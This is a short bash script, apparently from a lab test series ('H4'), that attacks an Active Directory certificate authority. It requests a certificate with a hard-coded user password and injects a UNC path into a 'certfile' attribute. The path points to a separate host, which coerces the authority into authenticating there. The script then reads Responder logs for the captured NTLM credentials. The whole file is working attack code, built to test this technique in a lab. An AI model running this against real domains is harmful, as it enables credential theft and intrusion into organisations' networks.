#!/bin/bash
# h4-certfile.sh - H4 certfile UNC test (block 9)
# Usage: h4-certfile.sh <label>
set -u
LABEL="${1:-run}"
mkdir -p /tmp/h4; cd /tmp/h4
export PATH=/home/labuser/cep/bin:$PATH
echo "=== H4 request: $LABEL ==="
cep req -u alice@lab.local -p 'P@ssw0rd-alice' -dc-ip 10.0.0.10 -ns 10.0.0.10 \
  -target 10.0.0.11 -ca LAB-CA01-CA -template User \
  --attribute 'certfile=\\10.0.0.50\share\alice.cer' -out "alice-h4-$LABEL" 2>&1 | tail -8
echo "=== responder hits (last 20 lines of log) ==="
LOG=$(ls -t /usr/share/responder/logs/*.txt 2>/dev/null | head -1)
echo "log=$LOG"
[ -n "$LOG" ] && tail -20 "$LOG"
